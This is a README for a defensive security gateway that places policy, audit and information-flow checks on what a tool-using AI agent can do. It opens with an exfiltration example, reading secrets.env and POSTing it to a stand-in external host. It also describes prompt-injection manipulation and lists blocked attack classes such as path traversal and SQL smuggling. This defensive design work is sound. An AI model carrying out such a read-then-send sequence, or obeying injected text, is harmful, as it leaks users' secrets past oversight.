# Agent Runtime Security

**A session-aware security gateway for tool-using AI agents.**

Developed by: **Yasar Mulani**

![status](https://img.shields.io/badge/phase-1%20of%205-blue) ![license](https://img.shields.io/badge/license-Apache--2.0-green) ![python](https://img.shields.io/badge/python-3.11%2B-blue)

---

## What problem does this solve?

An AI agent that can read files, call APIs and send email can be manipulated by text it reads: a web page, a document, an email. Per-call permission checks cannot stop the most important attack:

```text
read_file("secrets.env")                      allowed
http_post("https://external.example", body)   allowed
                                              → the secret has left
```

Each call is permitted on its own. Together they exfiltrate data.

Agent Runtime Security (ARS) sits between the agent and its tools. It assumes **the model may be fully manipulated** and limits what any model can cause:

- **Delegated authorisation.** The agent never exceeds the authority of the user it acts for.
- **Argument-level policy.** Not just "may call `read_file`", but "may read under `/workspace/docs`, with `..` and symlinks resolved".
- **Cross-call information-flow control.** Once a session has read secret data, that data cannot reach an external destination, even if the model paraphrases it.
- **Credential isolation, budgets and human approval** for sensitive actions.
- **Tamper-evident audit** of every request, decision and result.
- **Measured results.** Attack success rate *and* benign-task success rate, so security is never bought with silent uselessness.

## Try it (30 seconds)

```bash
git clone <repo-url> agent-runtime-security && cd agent-runtime-security
python -m pip install -e ".[dev]"
make demo     # Phase 1 walkthrough: real policy, attacks blocked, benign work allowed
make check    # lint + mypy --strict + all tests
```

`make demo` runs the real pipeline against `policies/example.yaml` and a simulated world. It shows legitimate work being allowed, then path traversal, symlink escape, SQL writes through a read-only agent, a confused-deputy attempt and disguised destinations being denied. It ends by showing the one gap per-call policy cannot close, which is Phase 2's job. `make demo-phase0` shows the pipeline guarantees on their own.

## Why is it designed this way?

Every significant decision has an [Architecture Decision Record](docs/adr/README.md) covering the context, the decision, rejected alternatives and costs:

| Decision | Short version |
| --- | --- |
| [ADR-001](docs/adr/ADR-001-pipeline-stage-order.md) | One fixed stage order. The egress check runs **before** execution, so leaks are prevented rather than logged. |
| [ADR-002](docs/adr/ADR-002-default-deny-single-grant-authority.md) | Default deny. Only the policy stage can grant; only the approval stage can approve. |
| [ADR-003](docs/adr/ADR-003-fail-closed-error-semantics.md) | Every error results in a denial. An action that cannot be audited does not happen. |
| [ADR-004](docs/adr/ADR-004-security-labels-and-coarse-taint.md) | Confidentiality × integrity labels. Coarse session-level taint first, because it is sound even when the model paraphrases. |
| [ADR-005](docs/adr/ADR-005-policy-representation.md) | A small, typed YAML policy language, with no code execution. |
| [ADR-006](docs/adr/ADR-006-tamper-evident-audit-log.md) | Hash-chained audit. Output is fingerprinted, never stored. Limitations are documented and tested. |
| [ADR-007](docs/adr/ADR-007-deterministic-time-and-identifiers.md) | Injected clock and identifiers, so sessions can be replayed byte for byte. |
| [ADR-008](docs/adr/ADR-008-simulated-tools-not-a-sandbox.md) | All tools are simulated. ARS is a policy layer, **not** a sandbox. |
| [ADR-009](docs/adr/ADR-009-canonicalise-before-authorise.md) | Policy checks the canonical resource (resolved path, parsed host, classified SQL), and the executor uses that same object. Read-only SQL is also enforced by the database engine. |
| [ADR-010](docs/adr/ADR-010-delegated-authority-as-intersection.md) | Effective permission = user grant ∩ agent grant. Delegation is explicit and grants are always scoped. |

The [threat model](docs/threat-model.md) defines the assets, attackers (including a fully manipulated agent), trust boundaries, and 15 security properties, each marked tested or planned.

## How does it work?

```text
Agent → Identity → Validation → Policy → Approval → Budget → Egress → Credentials → Executor
                                                               ↑                        │
                                                    Session ledger ← Ledger update ← Labelling
                                                                                        │
                                                                 labelled output → Agent
Every stage → append-only, hash-chained audit log
```

See [docs/architecture.md](docs/architecture.md) for the full diagram and a step-by-step walkthrough of one request.

## Where are the tests?

| Path | What it covers |
| --- | --- |
| `tests/unit/test_pipeline.py` | The seven pipeline invariants: ordering, default deny, signal ownership, approval semantics, fail closed, audit before execution, output withholding |
| `tests/unit/test_audit.py` | Chain integrity; detection of edits, deletes, reorders and forged self-hashes; file resume; refusing a tampered file; redaction; write failure |
| `tests/unit/test_labels.py` | Lattice laws, checked with property-based tests (Hypothesis) |
| `tests/unit/test_core.py` | Canonical encoding, deterministic clocks and identifiers, strict input validation |
| `tests/unit/test_vfs.py` | Path resolution with POSIX realpath semantics, symlinks, loops; property test that resolved paths are canonical |
| `tests/unit/test_normalizers.py` | URL, host, email and SQL canonicalisation, including parser-confusion cases |
| `tests/unit/test_database.py` | Read-only enforced by SQLite itself, with the classifier bypassed |
| `tests/policy/` | Policy loading (strict schema, mandatory scoping) and evaluation (intersection, approval, SQL mode, matching) |
| `tests/adversarial/test_phase1_attacks.py` | End-to-end attacks: traversal, symlink escape, SQL smuggling, confused deputy, disguised hosts, header injection, schema smuggling, audit hygiene |
| `tests/integration/test_benign_flows.py` | Legitimate work still succeeds |

CI runs lint, `mypy --strict`, the tests and the demo on Python 3.11–3.13.

## What has actually been validated?

**Phase 1 (current):** all through the real pipeline, asserting both the decision and that the simulated world was unchanged.

- ✅ Path traversal, symlink escape, `..` after a symlink, prefix-trap directories and symlink loops are denied.
- ✅ SQL writes through a read-only agent, stacked statements, PRAGMA, ATTACH, DDL and extension loading are denied. The read-only connection refuses writes even when the classifier is bypassed.
- ✅ A user cannot use an agent to exceed their own authority; a narrow agent stays narrow for a powerful user; undelegated and unknown principals are denied.
- ✅ POSTs to unlisted, userinfo-disguised, suffix-trap or odd-port hosts are denied; email with multiple or injected recipients or header injection is denied.
- ✅ Smuggled argument keys, wrong types and unknown tools are denied, and error details never echo argument values.
- ✅ Exfiltration payloads (`body`, `content`, `subject`) are fingerprinted in the audit log, never stored.
- ✅ Legitimate reads, writes, fetches, queries and partner POSTs succeed.
- ⚠️ **Known gap, tested on purpose:** an agent can read a secret inside its allowed root and POST it to an allowed host. Phase 2's egress stage closes this.

**Phase 0:**

- ✅ A call never executes without an explicit policy grant, including with an empty pipeline.
- ✅ Grants from the wrong stage, wrong return types and stage exceptions all result in a denial.
- ✅ A later stage (for example, egress) can deny a call that policy granted.
- ✅ The decision is durably audited before execution. If that write fails, the tool is not invoked.
- ✅ Audit edits, deletions, reorderings and single-event forgeries are detected and located.
- ✅ Raw tool output and sensitive argument values never appear in the audit log.
- ✅ Two runs with the same clock and inputs produce identical audit hashes.

**Not yet validated:** egress control, budgets, credential isolation and approvals (Phases 2 and 4), and attack success rates against a scripted agent (Phase 3).

## What remains unfinished?

| Phase | Scope | Status |
| --- | --- | --- |
| 0 | Threat model, ADRs, core types, pipeline, audit log | ✅ Done |
| 1 | Simulated tools, argument validation, policy engine, delegation | ✅ Done |
| 2 | Session ledger, egress check, budgets, credential broker, canaries | Planned |
| 3 | Mock agent, ~10 attack and ~10 benign scenarios, metrics, `make eval` | Planned |
| 4 | Data handles, hash-bound approvals, execution and policy replay | Planned |
| 5 | Real-LLM adapter, MCP adapter | Planned |

**v0.1** = Phases 0–3: `make test`, `make demo` and `make eval` all pass from a fresh clone, with the results table generated by script.

Known limitations, including ones that will remain by design, are in [docs/limitations.md](docs/limitations.md).

## Repository layout

```text
src/ars/
  core/       types, labels, canonical hashing, clock and id sources
  gateway/    the pipeline and stage interfaces
  audit/      hash-chained log, sinks, redaction
  tools/      tool catalogue, simulated fs/internet/outbox/database, executor, demo world
  validation/ argument canonicalisation and the VALIDATION stage
  policy/     policy schema, loader, IDENTITY and POLICY stages
  runtime.py  build_gateway(): assembles the pipeline
docs/         threat model, architecture, limitations, ADRs
examples/     runnable walkthroughs
tests/        unit, policy, adversarial and integration tests
policies/     policy files (example.yaml)
scenarios/    benign and attack scenarios (Phase 3)
```

## License

Apache-2.0. See [LICENSE](LICENSE) and [NOTICE](NOTICE).

Copyright (c) 2026-Present Yasar Mulani.
